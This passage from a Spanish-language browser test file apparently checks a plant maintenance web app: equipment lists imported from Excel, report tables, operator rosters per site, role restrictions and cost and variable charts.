    fake.crear(prep.libro, 'EquiposEmpresas', [['Empresa', 'Numero', 'Categoria', 'Tipo', 'Equipo'],
      ...Array.from({ length: 8 }, (_, i) => ['Empresa vieja', String(i + 1), 'Bomba', '', 'Bomba ' + (i + 1)])]);
    await p.setInputFiles('#eqEmpArchivo', { name: 'Inventario_Equipos.xlsx', mimeType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', buffer: excel });
    await p.waitForSelector('#eqEmpVista button');
    const vista = await p.$eval('#eqEmpVista', el => el.textContent.replace(/\s+/g, ' ').trim());
    await p.click('#eqEmpVista button');
    await p.waitForFunction(() => !document.querySelector('#eqEmpVista button'));
    const r = await p.evaluate(async () => {
      await _cargarGraficas(); // Chart.js se pide bajo demanda (auditoría R-02): aquí se revisan las gráficas
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = { libro: GOOGLE_CONFIG.spreadsheetId, actual: document.getElementById('eqEmpActual').textContent.replace(/\s+/g, ' ').trim() };
      document.getElementById('equiposEmpresasOverlay').remove();
      out.grupos = JSON.parse(JSON.stringify(EQUIPOS_POR_SEDE.antioquia));
      // Al volver a abrir la app: la lista sale de la hoja (y queda copia en el equipo).
      EQUIPOS_POR_SEDE.antioquia = {};
      _invalidarCacheHoja(SH.equiposEmpresas);
      await cargarEquiposEmpresas();
      out.recargada = JSON.stringify(EQUIPOS_POR_SEDE.antioquia) === JSON.stringify(out.grupos);
      out.copiaLocal = (JSON.parse(localStorage.getItem('equiposEmpresas_antioquia') || '[]')).length;
      // Orden nueva: primero la empresa, después su equipo (con el nombre corto).
      showPanel('nueva'); await espera(100);
      const emp = document.getElementById('f_empresa'), eq = () => document.getElementById('f_equipo');
      out.empresas = [...emp.options].map(o => o.textContent);
      emp.value = 'Planta Uno - Norte'; emp.dispatchEvent(new Event('change'));
      out.equiposUno = [...eq().options].map(o => o.textContent);
      emp.value = 'Planta Dos'; emp.dispatchEvent(new Event('change'));
      eq().value = 'Planta Dos · Compresor ATLAS GA11';
      inicializarCampoEquipo(); // llega la lista de la hoja con la orden a medio hacer
      out.conservada = document.getElementById('f_empresa').value + ' | ' + eq().value;
      // Editor de órdenes: agrupado por empresa, la opción dice el equipo y guarda el nombre completo.
      const sel = document.createElement('select');
      sel.innerHTML = _renderOptionsGrupo(_gruposEquiposParaOrden('antioquia'));
      out.editor = [...sel.querySelectorAll('optgroup')].map(g => g.label + ': ' + [...g.children].map(o => o.textContent + '=' + o.value).join(', '));
      // Hoja de Vida: los datos del Excel cuando no se han escrito.
      hvdModoActual = 'operacion';
      await hvdSeleccionarEquipo('Planta Uno - Norte · Secador KAESER KRD30');
      out.hvd = ['hvd_descripcion', 'hvd_marca', 'hvd_modelo', 'hvd_serie', 'hvd_datos'].map(id => document.getElementById(id)?.value);
      out.hvdLista = [...document.querySelectorAll('#hvdListaEquipos .hvd-grupo')].map(g => g.textContent);
      out.hvdItems = [...document.querySelectorAll('#hvdListaEquipos [data-onclick^="hvdSeleccionarEquipo"]')].map(d => d.textContent.trim());
      // Plan de Mantenimiento: los equipos de las empresas, no la lista de Zipaquirá.
      abrirPlanMantenimiento('antioquia'); await espera(300);
      const registro = () => document.getElementById('pmRegistroHorasContenido');
      out.planGrupos = [...registro().querySelectorAll(':scope > div > div:first-child')].map(d => d.textContent.trim());
      out.planEquipos = [...registro().querySelectorAll('tbody td:first-child strong')].map(td => td.textContent.trim());
      pmMostrarSubTab('configinformes'); await espera(300);
      out.planHoraBase = [...document.querySelectorAll('#pmHoraBaseContenido .pm-hora-base')].map(i => i.dataset.equipo);
      // Sin lista cargada: un aviso, no los equipos de otra sede; y al llegar la lista se vuelve a pintar.
      const guardada = EQUIPOS_POR_SEDE.antioquia;
      EQUIPOS_POR_SEDE.antioquia = {};
      pmMostrarSubTab('registro'); await espera(300);
      out.planSinLista = registro().textContent.trim();
      await cargarEquiposEmpresas(); await espera(300);
      out.planAlLlegar = registro().querySelectorAll('tbody tr').length;
      EQUIPOS_POR_SEDE.antioquia = guardada;
      volverDePlanMantenimiento();
      // Dashboard: gasto por empresa (las de la lista y las de órdenes viejas).
      const orden = (equipo, costo, estado = 'Cerrada') => ({ Equipo: equipo, Estado: estado, repuestos: [{ cantidad: 1, costoUnitario: costo }], insumos: [] });
      renderGraficasAntioquia([orden('Planta Dos · Compresor ATLAS GA11', 300000), orden('Planta Dos · Compresor ATLAS GA11', 50000, 'Abierta'),
        orden('Planta Uno - Norte · Tanque Pulmón', 120000), orden('Planta Vieja · Bomba', 80000)]);
      out.titulos = [...document.querySelectorAll('#gridEmpresasAntioquia .card-head')].map(h => h.textContent);
      out.general = { labels: window._chartGastoEmpresaGeneral.data.labels, datos: window._chartGastoEmpresaGeneral.data.datasets[0].data };
      out.dos = { labels: window._chartEmpresaAntioquia_1.data.labels, datos: window._chartEmpresaAntioquia_1.data.datasets[0].data };
      // Con un repuesto cambiado sin orden (salida a la Hoja de Vida), suma al gasto de su empresa.
      renderGraficasAntioquia([orden('Planta Dos · Compresor ATLAS GA11', 300000)], [{ equipo: 'Planta Dos · Compresor ATLAS GA11', costo: 20000 }]);
      out.conDirecto = window._chartGastoEmpresaGeneral.data.datasets[0].data;
      // Un operario no puede cambiar la lista.
      usuarioRol = 'operario';
      const alertas = []; window.alert = m => alertas.push(m);
      abrirEquiposEmpresas();
      out.operario = { overlay: !!document.getElementById('equiposEmpresasOverlay'), alertas };
      // Al salir del todo, la copia local de la lista se borra.
      _limpiarCopiasLocalesAlSalir();
      out.copiaTrasSalir = localStorage.getItem('equiposEmpresas_antioquia');
      // Las demás sedes siguen igual: un solo selector con sus grupos y sin el menú.
      usuarioRol = 'admin'; operacionActual = 'zipaquira';
      renderSidebarOperaciones(); showPanel('nueva'); inicializarCampoEquipo();
      out.zipaquira = { empresa: !!document.getElementById('f_empresa'), grupos: document.querySelectorAll('#f_equipo optgroup').length,
        menu: document.querySelectorAll('[data-onclick="abrirEquiposEmpresas()"]').length };
      return out;
    });
    const hoja = fake.hoja(r.libro, 'EquiposEmpresas');
    check('Antioquia: el cargador lee el Excel por bloques (empresa, tarifa, tabla), deja una sola vez la fila repetida y guarda la lista en la hoja sin las tarifas',
      prep.enMenu === 1 && /Todavía no hay equipos/.test(prep.vacia)
      && /2 empresa\(s\) · 5 equipo\(s\)/.test(vista) && /1 fila\(s\) repetida/.test(vista)
      && /2 empresa\(s\) · 5 equipo\(s\)/.test(r.actual)
      && JSON.stringify(hoja[0]) === JSON.stringify(['Empresa', 'Numero', 'Categoria', 'Tipo', 'Equipo', 'Marca', 'Modelo', 'Serial', 'HP', 'CambioEquipo', 'Observaciones'])
      && hoja.length === 6 && hoja[1][0] === 'Planta Uno - Norte' && hoja[5][0] === 'Planta Dos' && hoja[5][10] === 'Pendiente revisión'
      && !hoja.flat().some(c => /1500000|900000|tarifa/i.test(c)),
      { prep, vista, hoja });
    check('Antioquia: la lista queda por empresa (dos equipos con el mismo nombre se distinguen por el serial; sin descripción, por categoría y tipo), se vuelve a leer de la hoja y queda copia en el equipo',
      JSON.stringify(r.grupos) === JSON.stringify({
        'Planta Uno - Norte': ['Planta Uno - Norte · Compresor KAESER SK25', 'Planta Uno - Norte · Secador KAESER KRD30', 'Planta Uno - Norte · Compresor KAESER SK25 (S-101)', 'Planta Uno - Norte · Tanque Pulmón'],
        'Planta Dos': ['Planta Dos · Compresor ATLAS GA11'] })
      && r.recargada && r.copiaLocal === 5,
      { grupos: r.grupos, recargada: r.recargada, copiaLocal: r.copiaLocal });
    check('Antioquia: la orden nueva pide la empresa y luego su equipo, y lo elegido se conserva si la lista se vuelve a dibujar; el editor agrupa por empresa',
      JSON.stringify(r.empresas) === JSON.stringify(['Seleccionar empresa...', 'Planta Uno - Norte', 'Planta Dos'])
      && JSON.stringify(r.equiposUno) === JSON.stringify(['Seleccionar equipo...', 'Compresor KAESER SK25', 'Secador KAESER KRD30', 'Compresor KAESER SK25 (S-101)', 'Tanque Pulmón'])
      && r.conservada === 'Planta Dos | Planta Dos · Compresor ATLAS GA11'
      && r.editor[1] === 'Planta Dos: Compresor ATLAS GA11=Planta Dos · Compresor ATLAS GA11' && r.editor.length === 2,
      { empresas: r.empresas, equiposUno: r.equiposUno, conservada: r.conservada, editor: r.editor });
    check('Antioquia: la Hoja de Vida trae marca, modelo y serial del Excel; el Dashboard grafica el gasto de cada empresa (también las de órdenes viejas, solo órdenes cerradas)',
      JSON.stringify(r.hvd) === JSON.stringify(['Secador KAESER KRD30', 'KAESER', 'KRD30', 'S-200', 'Categoría: Secador · Tipo: Refrigerado'])
      && JSON.stringify(r.hvdLista) === JSON.stringify(['Planta Uno - Norte', 'Planta Dos'])
      && r.hvdItems.length === 5 && r.hvdItems[1] === 'Secador KAESER KRD30' && !r.hvdItems.some(t => t.includes('·'))
      && JSON.stringify(r.titulos) === JSON.stringify(['Planta Uno - Norte', 'Planta Dos', 'Planta Vieja'])
      && JSON.stringify(r.general) === JSON.stringify({ labels: ['Planta Uno - Norte', 'Planta Dos', 'Planta Vieja'], datos: [120000, 300000, 80000] })
      && JSON.stringify(r.dos) === JSON.stringify({ labels: ['Compresor ATLAS GA11'], datos: [300000] })
      && JSON.stringify(r.conDirecto) === JSON.stringify([0, 320000]),
      { conDirecto: r.conDirecto, hvd: r.hvd, hvdLista: r.hvdLista, hvdItems: r.hvdItems, titulos: r.titulos, general: r.general, dos: r.dos });
    check('Antioquia: el Plan de Mantenimiento muestra los equipos de las empresas (una sección por empresa, no la lista de Zipaquirá); sin lista avisa, y se vuelve a pintar cuando llega',
      JSON.stringify(r.planGrupos) === JSON.stringify(['Planta Uno - Norte', 'Planta Dos'])
      && JSON.stringify(r.planEquipos) === JSON.stringify(['Compresor KAESER SK25', 'Secador KAESER KRD30', 'Compresor KAESER SK25 (S-101)', 'Tanque Pulmón', 'Compresor ATLAS GA11'])
      && r.planHoraBase.length === 5 && r.planHoraBase[4] === 'Planta Dos · Compresor ATLAS GA11' && !r.planHoraBase.includes('CB1')
      && /Todavía no hay equipos cargados/.test(r.planSinLista) && r.planAlLlegar === 5,
      { planGrupos: r.planGrupos, planEquipos: r.planEquipos, planHoraBase: r.planHoraBase, planSinLista: r.planSinLista, planAlLlegar: r.planAlLlegar });
    check('Antioquia: un operario no puede cambiar la lista; al salir se borra la copia local; las demás sedes siguen con su selector de siempre',
      !r.operario.overlay && r.operario.alertas.length === 1 && r.copiaTrasSalir === null
      && !r.zipaquira.empresa && r.zipaquira.grupos > 0 && r.zipaquira.menu === 0 && errs.length === 0,
      { operario: r.operario, copiaTrasSalir: r.copiaTrasSalir, zipaquira: r.zipaquira, errs: errs.slice(0, 3) });
    await ctx.close();
  }
  {
    // Motor de los reportes técnicos (auditoría M-02): las 7 tablas salen
    // del mismo dibujante (con sus columnas, apiladas en celular) y sus
    // botones Ver / PDF abren el reporte de esa fila, con la sede.
    const { ctx, p, errs } = await nuevaPagina(b);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      operacionActual = 'zipaquira';
      _filtrarReportesPorFecha = l => l; _traerReportesSiFaltan = () => false;
      let impreso = '';
      _entregarDocumentoImprimible = html => { impreso = html; };
      window.open = () => null;
      const base = { Fecha: '2026-11-19', Hora: '6:00 a.m.', Tecnico: 'Otras', TecnicoOtro: 'Yesid Ulloa', Observaciones: 'Todo normal' };
      const muestras = {
        compresores: { Codigo: 'RC-1', Compresor: 'CA1' }, secadores: { Codigo: 'RS-1', Secador: 'Hankinson #1' },
        drycoolers: { Codigo: 'RD-1', Drycooler: 'D1' }, decorado: { Codigo: 'RDEC-1', Compresor: 'CD1', LaboresCompresor: 'Purga; Limpieza' },
        emergencia: { Codigo: 'RE-1', Compresor: 'CE1' }, presiondrycooler: { Codigo: 'RPD-1', PresionDrycooler1: '30' },
        formacion: { Codigo: 'RMF-1', Maquina: 'F1', Seccion: '7', ReferenciaBotella: 'BOT-355' },
      };
      const out = {};
      for (const [clave, extra] of Object.entries(muestras)) {
        const def = REPORTES_TECNICOS_DEF[clave];
        def.poner([{ ...base, ...extra }]);
        def.redibujar(); await espera(30);
        const tabla = document.querySelector('#' + def.prefijo + '_tablaWrap table');
        const encabezado = [...tabla.querySelectorAll('thead th')].map(t => t.textContent).filter(Boolean).join(',');
        const celdas = [...tabla.querySelectorAll('tbody td')].map(t => t.textContent.trim()).filter(Boolean).join(',');
        tabla.querySelector('button[aria-label^="Ver"]').click(); await espera(30);
        const ventana = [...document.querySelectorAll('body > div')].pop();
        const vista = ventana.textContent.replace(/\s+/g, ' ');
        ventana.remove();
        impreso = ''; tabla.querySelector('button[aria-label^="PDF"]').click(); await espera(30);
        out[clave] = { apilada: tabla.classList.contains('tabla-datos'), encabezado, celdas,
          vista: vista.includes(def.titulo + ' — ' + extra.Codigo) && vista.includes('O-I ZIPAQUIRA') && vista.includes('Yesid Ulloa'),
          pdf: (impreso.match(/<title>([^<]*)<\/title>/) || [])[1] || '' };
      }
      out.labores = /<li>Purga<\/li><li>Limpieza<\/li>/.test(_construirHtmlReporteDecorado({ ...base, ...muestras.decorado }));
      return out;
    });
    const enc = Object.fromEntries(Object.entries(r).filter(([k]) => k !== 'labores').map(([k, v]) => [k, v.encabezado]));
    check('Motor de reportes (M-02): las 7 tablas con el mismo formato y sus columnas (Presión Drycooler sin hora; Formación con máquina, sección y referencia)',
      JSON.stringify(enc) === JSON.stringify({
        compresores: 'Código,Fecha,Hora,Compresor,Técnico', secadores: 'Código,Fecha,Hora,Secador,Técnico', drycoolers: 'Código,Fecha,Hora,Drycooler,Técnico',
        decorado: 'Código,Fecha,Hora,Compresor,Técnico', emergencia: 'Código,Fecha,Hora,Compresor,Técnico', presiondrycooler: 'Código,Fecha,Técnico',
        formacion: 'Código,Fecha,Hora,Máquina,Sección,Referencia,Técnico' })
      && Object.values(r).filter(v => v.apilada !== undefined).every(v => v.apilada && /Yesid Ulloa/.test(v.celdas)) && r.formacion.celdas === 'RMF-1,19/11/2026,6:00 a.m.,F1,7,BOT-355,Yesid Ulloa',
      enc);
    check('Motor de reportes (M-02): Ver abre el reporte de esa fila con la sede y el técnico; el PDF lleva la sede en el título; las labores salen como lista',
      Object.entries(r).filter(([k]) => k !== 'labores').every(([, v]) => v.vista && / — O-I ZIPAQUIRA$|ZIPAQUIRA/.test(v.pdf)) && r.labores && errs.length === 0,
      { r, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Operarios de planta de Zipaquirá 1 ("¿Quién la realizó?" en
    // Actividades y el formulario de observaciones): entran los técnicos
    // nuevos y salen los que se fueron, una sola vez; después la lista la
    // maneja el admin y lo que haga no se deshace. Zipaquirá 2, aparte.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await asegurarHoja(SH.operariosPlanta, OPERARIOS_PLANTA_COLS);
      await appendHoja(SH.operariosPlanta, [['George Mazuera', 'SI'], ['Sebastián Rodríguez Gómez', 'SI'], ['Ana Prueba', 'SI'], ['Carlos Pena', 'NO'], ['Luis Viejo', 'NO']]);
      _invalidarCacheHoja(SH.operariosPlanta);
      const out = {};
      await cargarOperariosPlanta(true);
      out.primera = operariosPlantaActivos().join(',');
      // Un admin vuelve a activar a uno que salió: el ajuste no se repite.
      usuarioRol = 'admin';
      await _marcarOperarioPlanta('George Mazuera', true);
      _invalidarCacheHoja(SH.operariosPlanta);
      await cargarOperariosPlanta(true);
      out.despues = operariosPlantaActivos().join(',');
      // Zipaquirá 2: sin ajustes, y no se queda con la lista de Zipaquirá 1.
      operacionActual = 'zipaquira2'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      await cargarOperariosPlanta();
      out.zipa2 = operariosPlantaActivos().join(',');
      out.libros = [OPERACIONES.zipaquira.spreadsheetId, OPERACIONES.zipaquira2.spreadsheetId];
      return out;
    });
    const zipa1 = fake.hoja(r.libros[0], 'OperariosPlanta').slice(1).map(f => f[0] + ':' + f[1]);
    check('Operarios de Zipaquirá 1: entran Cristofer Ardila, Carlos Peña, Jhonatan Jimenez, Daniel Alarcon y Yesid Ulloa (Carlos Pena, que estaba quitado, vuelve sin repetirse) y salen George Mazuera y Sebastián Rodríguez',
      r.primera === 'Ana Prueba,Carlos Pena,Cristofer Ardila,Daniel Alarcon,Jhonatan Jimenez,Yesid Ulloa'
      && JSON.stringify(zipa1) === JSON.stringify(['George Mazuera:SI', 'Sebastián Rodríguez Gómez:NO', 'Ana Prueba:SI', 'Carlos Pena:SI', 'Luis Viejo:NO',
        'Cristofer Ardila:SI', 'Jhonatan Jimenez:SI', 'Daniel Alarcon:SI', 'Yesid Ulloa:SI']),
      { primera: r.primera, zipa1 });
    check('Operarios de Zipaquirá 1: el ajuste se hace una sola vez (si el admin vuelve a activar a alguien, queda); Zipaquirá 2 no cambia ni ve la lista de Zipaquirá 1',
      r.despues === 'Ana Prueba,Carlos Pena,Cristofer Ardila,Daniel Alarcon,George Mazuera,Jhonatan Jimenez,Yesid Ulloa' && r.zipa2 === '' && errs.length === 0,
      { despues: r.despues, zipa2: r.zipa2, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Técnicos nuevos de Zipaquirá 1: salen en la lista de los 7 reportes
    // técnicos, también en Presión Drycooler, que no tiene "Otras"; y el que
    // salió de la lista ya no aparece en ninguno.
    // Zipaquirá 2 sigue armando la suya con los que ya reportaron allá.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await showPanel('cronograma'); await espera(400);
      const nuevos = ['Cristofer Ardila', 'Carlos Peña', 'Jhonatan Jimenez', 'Daniel Alarcon', 'Yesid Ulloa'];
      const faltan = {}, sobran = {};
      for (const [tab, prefijo] of [['compresores', 'rc'], ['formacion', 'rmf'], ['secadores', 'rs'], ['drycoolers', 'rd'], ['decorado', 'rdec'], ['emergencia', 're'], ['presiondrycooler', 'rpd']]) {
        cronMostrarSubTab(tab); await espera(150);
        const opciones = [...document.querySelectorAll('#' + prefijo + '_tecnico option')].map(o => o.value);
        const sinEllos = nuevos.filter(n => !opciones.includes(n));
        if (sinEllos.length) faltan[tab] = sinEllos;
        const quitados = opciones.filter(o => /Mazuera|Sebasti[aá]n Rodr[ií]guez/i.test(o));
        if (quitados.length) sobran[tab] = quitados;
      }
      operacionActual = 'zipaquira2'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      await inicializarPanelCronograma(); cronMostrarSubTab('compresores'); await espera(400);
      return { faltan, sobran, zipa2: [...document.querySelectorAll('#rc_tecnico option')].map(o => o.value).join(',') };
    });
    check('Técnicos de Zipaquirá 1: Cristofer Ardila, Carlos Peña, Jhonatan Jimenez, Daniel Alarcon y Yesid Ulloa en la lista de los 7 reportes técnicos (Presión Drycooler incluido), George Mazuera y Sebastián Rodríguez ya no; Zipaquirá 2 sigue con la suya (sus 5 operarios)',
      Object.keys(r.faltan).length === 0 && Object.keys(r.sobran).length === 0 && r.zipa2 === ',Arlins Vela,Carlos Peña,Cristian Rozo,Jefry Gomez,Yesid Ulloa,Otras' && errs.length === 0, { r, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Variables en Zipaquirá 2: los compresores de su reporte (sin franja:
    // cada lectura a la hora en que se guardó) y la entrega de turno de la
    // sala (temperaturas, cuántos equipos en cada estado, el estado de cada
    // uno y la subestación). Zipaquirá 1 sigue con sus 6 apartados, más el de sus bombas de vacío.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    const preparar = await p.evaluate(() => {
      operacionActual = 'zipaquira2';
      const cols = _columnasEntregaSala('zipaquira2');
      const baja = EQUIPOS_ZIPAQUIRA2['Baja Presión'];
      const entrega = (fecha, turno, estadoBaja, extra) => cols.map(c => {
        const valores = Object.assign({ Codigo: 'ET-' + fecha + turno, Fecha: fecha, TurnoId: turno, EntregadoPor: 'Ana', Estado: 'Activo' }, extra);
        if (c in valores) return valores[c];
        const i = baja.findIndex(e => c === e + ' · Estado');
        return i >= 0 ? estadoBaja(i) : '';
      });
      const sub = baja[0] + ' · Subestación';
      const filasEntrega = [cols,
        entrega('2026-10-01', 'manana', i => i < 6 ? 'Operando' : i < 9 ? 'Respaldo' : 'Fuera de servicio',
          { TemperaturaSala: '30.5', TemperaturaAmbiente: '14', [sub]: 'SUB 1', 'Línea verde · Bomba 1': 'Habilitada', 'Línea verde · Bomba 2': 'Habilitada', 'Línea verde · Bomba 3': 'No habilitada' }),
        // Guardada antes que la de la tarde: el orden lo da el turno, no la fila
        entrega('2026-10-01', 'noche', i => i < 5 ? 'Operando' : i < 9 ? 'Respaldo' : 'Fuera de servicio',
          { TemperaturaSala: '32', TemperaturaAmbiente: '12', [sub]: 'SUB 3' }),
        entrega('2026-10-01', 'tarde', i => i < 7 ? 'Operando' : 'Respaldo', { TemperaturaSala: '31', TemperaturaAmbiente: '16' }),
        entrega('2026-10-02', 'manana', () => 'Operando', { TemperaturaSala: '99', Estado: 'Eliminada' }),
        entrega('2026-10-05', 'manana', () => 'Operando', { TemperaturaSala: '20' }),
      ];
      const reg = (h, m) => new Date(2026, 9, 1, h, m).toISOString();
      // RC-1 a RC-4 son del formato anterior (columnas de Zipaquirá); RC-5, del nuevo.
      const filasRc = [['Codigo', 'Fecha', 'Hora', 'Compresor', 'BPresionSistema', 'BAmperajeArrancador', 'FechaRegistro', 'Estado', 'Z2PresionSistema', 'Z2Amperaje'],
        ['RC-1', '2026-10-01', '', baja[0], '95', '180', reg(15, 20), 'Activo', '', ''],
        ['RC-2', '2026-10-01', '', baja[0], '90', '170', reg(8, 5), 'Activo', '', ''],
        ['RC-3', '2026-10-01', '', baja[1], '70', '100', reg(9, 0), 'Activo', '', ''],
        ['RC-4', '2026-10-01', '', baja[0], '10', '10', reg(10, 0), 'Eliminada', '', ''],
        ['RC-5', '2026-10-01', '', baja[0], '', '', reg(18, 0), 'Activo', '92', '175'],
      ];
      return { filasEntrega, filasRc, baja: baja.slice(0, 2) };
    });
    fake.crear(id, 'ReporteCompresores', preparar.filasRc);
    const r = await p.evaluate(async ({ filasEntrega }) => {
      await _cargarGraficas(); // Chart.js se pide bajo demanda (auditoría R-02): aquí se revisan las gráficas
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      // Una librería de gráficas de mentira que guarda lo que se le pide
      // dibujar (la real viene de internet y aquí puede no estar).
      window.Chart = function (_c, cfg) { this.data = cfg.data; this.options = cfg.options; this.destroy = () => {}; this.resize = () => {}; };
      renderSidebarOperaciones();
      const out = {
        menu: [...document.querySelectorAll('#sidebarOperaciones [data-onclick^="abrirVariables"]')].map(d => d.textContent.trim()).join(', '),
      };
      abrirVariables('secadores');   // no lo tiene: abre el primero que sí
      const pestanas = () => [...document.querySelectorAll('#panel-variables .inv-subtab')].filter(x => x.offsetParent).map(x => x.dataset.vartab).join(',');
      out.pestanas = pestanas();
      out.abre = document.querySelector('#panel-variables .inv-subtab.active').dataset.vartab;
      const grupos = sel => [...document.querySelectorAll(sel + ' optgroup')].map(g => g.label + ':' + g.children.length).join(' | ');
      out.gruposEquipo = grupos('#varEquipo-compresores');
      out.conIR = [...document.querySelectorAll('#varEquipo-compresores option')].some(o => /^IR\b/.test(o.value));
      const graficar = async (key, equipo, desde, hasta) => {
        document.getElementById('varEquipo-' + key).value = equipo;
        document.getElementById('varDesde-' + key).value = desde;
        document.getElementById('varHasta-' + key).value = hasta;
        await variablesGraficar(key); await espera(100);
        const c = document.getElementById('varGraficas-' + key);
        const tarjeta = t => [...c.querySelectorAll('.var-grid > div')].find(d => d.firstElementChild.textContent.trim() === t);
        return {
          texto: c.textContent.replace(/\s+/g, ' ').trim(),
          graficas: _variablesCharts.length,
          etiquetas: _variablesCharts[0] ? _variablesCharts[0].data.labels.join(',') : '',
          serie: t => { const i = [...c.querySelectorAll('.var-grid > div')].indexOf(tarjeta(t)); return i < 0 ? null : _variablesCharts[i].data.datasets[0].data.join(','); },
          resumen: t => tarjeta(t)?.children[1].textContent.replace(/\s+/g, ' ').trim(),
          titulos: [...c.querySelectorAll('.var-grid > div')].map(d => d.firstElementChild.textContent.trim()),
          grupos: [...c.querySelectorAll('#varFiltroGrupo option')].map(o => o.value).filter(Boolean).join(' | '),
          msg: document.getElementById('varMsg-' + key).textContent,
        };
      };
      // Compresores: JOY 2 con sus dos lecturas en el orden en que se tomaron
      const g1 = await graficar('compresores', EQUIPOS_ZIPAQUIRA2['Baja Presión'][0], '2026-10-01', '2026-10-01');
      const serieN = i => (i < 0 || !_variablesCharts[i]) ? null : _variablesCharts[i].data.datasets[0].data.map(v => v ?? '').join(',');
      out.rc = { graficas: g1.graficas, etiquetas: g1.etiquetas, grupos: g1.grupos, titulos: g1.titulos.join(' | '),
        presionNueva: serieN(g1.titulos.indexOf('Presión del sistema [PSI]')), presionAnterior: serieN(g1.titulos.lastIndexOf('Presión del sistema [PSI]')),
        lecturas: /3 lecturas/.test(g1.texto), sinPdt: !g1.titulos.some(t => /PDT|estator de motor [ABC]/i.test(t)), msg: g1.msg,
        catalogo: _catalogoDeVariables().filter(f => f.equipo === EQUIPOS_ZIPAQUIRA2['Baja Presión'][0] && f.hoja === SH.reporteCompresores).map(f => f.columna).join() };
      // Entrega de turno sin hoja todavía: lo dice, sin error
      abrirVariables('entregasala');
      out.opciones = [...document.querySelectorAll('#varEquipo-entregasala option')].map(o => o.value).join(' | ');
      out.etiquetaLista = document.querySelector('label[for="varEquipo-entregasala"]').textContent;
      const g0 = await graficar('entregasala', 'Resumen del turno', '2026-10-01', '2026-10-03');
      out.sinHoja = g0.texto + ' | ' + g0.msg;
      return out;
    }, preparar);
    fake.crear(id, 'EntregaTurnoSala', preparar.filasEntrega);
    const r2 = await p.evaluate(async () => {
      await _cargarGraficas(); // Chart.js se pide bajo demanda (auditoría R-02): aquí se revisan las gráficas
      const espera = ms => new Promise(x => setTimeout(x, ms));
      _invalidarCacheHoja(SH.entregaTurnoSala);
      const c = () => document.getElementById('varGraficas-entregasala');
      const graficar = async (parte) => {
        document.getElementById('varEquipo-entregasala').value = parte;
        await variablesGraficar('entregasala'); await espera(100);
        const tarjetas = [...c().querySelectorAll('.var-grid > div')];
        const de = t => tarjetas.findIndex(d => d.firstElementChild.textContent.trim() === t);
        return {
          graficas: _variablesCharts.length, titulos: tarjetas.map(d => d.firstElementChild.textContent.trim()),
          etiquetas: _variablesCharts[0] ? _variablesCharts[0].data.labels.join(',') : '',
          serie: t => { const i = de(t); return i < 0 ? null : _variablesCharts[i].data.datasets[0].data.map(v => v === null ? '-' : v).join(','); },
          resumen: t => { const i = de(t); return i < 0 ? null : tarjetas[i].children[1].textContent.replace(/\s+/g, ' ').trim(); },
          // Las marcas que pone el eje (una por valor de la lista) con su texto, y si va en escalones
          eje: t => { const i = de(t); if (i < 0) return null; const y = _variablesCharts[i].options.scales.y; const eje = {}; y.afterBuildTicks(eje);
            return eje.ticks.map(m => y.ticks.callback(m.value)).join(',') + '|' + _variablesCharts[i].data.datasets[0].stepped; },
          grupos: [...c().querySelectorAll('#varFiltroGrupo option')].map(o => o.value).filter(Boolean).join(' | '),
          texto: c().textContent.replace(/\s+/g, ' '),
        };
      };
      const out = {};
      const res = await graficar('Resumen del turno');
      out.resumen = { graficas: res.graficas, titulos: res.titulos.join(' | '), etiquetas: res.etiquetas, grupos: res.grupos,
        sala: res.serie('Temperatura de sala [°C]'), ambiente: res.serie('Temperatura ambiente [°C]'),
        baja: res.serie('Compresores de Baja Presión: operando (de 10)'), alta: res.resumen('Compresores de Alta Presión: operando (de 12)'),
        verde: res.serie('Bombas de agua · Línea verde: habilitadas (de 3)'), lecturas: /3 lecturas · 2026-10-01 a 2026-10-01/.test(res.texto) };
      const bajaTit = EQUIPOS_ZIPAQUIRA2['Baja Presión'][0];
      const sec = await graficar('Compresores de Baja Presión');
      out.seccion = { graficas: sec.graficas, grupos: sec.grupos,
        operando: sec.serie('Operando (de 10)'), respaldo: sec.serie('Respaldo (de 10)'), fuera: sec.serie('Fuera de servicio (de 10)'),
        estado: sec.serie(bajaTit), eje: sec.eje(bajaTit),
        ultimo: sec.serie(EQUIPOS_ZIPAQUIRA2['Baja Presión'][9]) };
      // La subestación es la segunda tarjeta con el nombre del compresor
